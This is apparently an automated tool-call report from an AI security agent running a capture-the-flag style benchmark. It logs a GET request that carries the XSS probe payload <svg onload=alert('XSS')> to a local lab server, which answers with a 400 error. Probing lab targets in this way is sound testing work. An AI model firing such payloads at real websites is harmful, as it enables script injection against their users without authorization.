# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: tool-call-251efeb2be6ef4fc8babf46e
- **Identifier**: probe_svg_onload

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
https: auto
keyword: onload
max-body-size: 4096
max-requests: 100
method: GET
query: {}
redirect-times: 3
runtime_id: acafb3f2-06de-4290-b297-40d837aeb97a
timeout: 10
url: http://127.0.0.1:32959/page?name=<svg onload=alert('XSS')>
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 0,
  "duration_ms": 10,
  "filter_reason": "",
  "filtered": false,
  "keyword": "onload",
  "keyword_match_count": 1,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 0,
  "transport_error": null
}

OBSERVATIONS:
[info] request: GET http://127.0.0.1:32959/page?name=<svg onload=alert('XSS')>
[info] request packet (205 bytes):
GET /page?name=<svg onload=alert('XSS')> HTTP/1.1
Host: 127.0.0.1:32959
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] response: <head> (body size: 0)
[info] response packet (281 bytes):
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;svg onload=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>


[info] searching keyword pattern: onload
[info] keyword match:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;svg onload=alert('XSS')&gt; HTTP/1.1").
                                                                ^~~~~~~                            
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 



ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/10_session_20261201_acafb/task_react-http12700132959the_main_goal_i-3Mrh4JXV/tool_calls/8_do_http_request_probe_svg_onload/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/10_session_20261201_acafb/task_react-http12700132959the_main_goal_i-3Mrh4JXV/tool_calls/8_do_http_request_probe_svg_onload/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/10_session_20261201_acafb/task_react-http12700132959the_main_goal_i-3Mrh4JXV/tool_calls/8_do_http_request_probe_svg_onload/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/10_session_20261201_acafb/task_react-http12700132959the_main_goal_i-3Mrh4JXV/tool_calls/8_do_http_request_probe_svg_onload/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/10_session_20261201_acafb/task_react-http12700132959the_main_goal_i-3Mrh4JXV/tool_calls/8_do_http_request_probe_svg_onload/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/10_session_20261201_acafb/task_react-http12700132959the_main_goal_i-3Mrh4JXV/tool_calls/8_do_http_request_probe_svg_onload/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/10_session_20261201_acafb/task_react-http12700132959the_main_goal_i-3Mrh4JXV/tool_calls/8_do_http_request_probe_svg_onload/manifest.json)
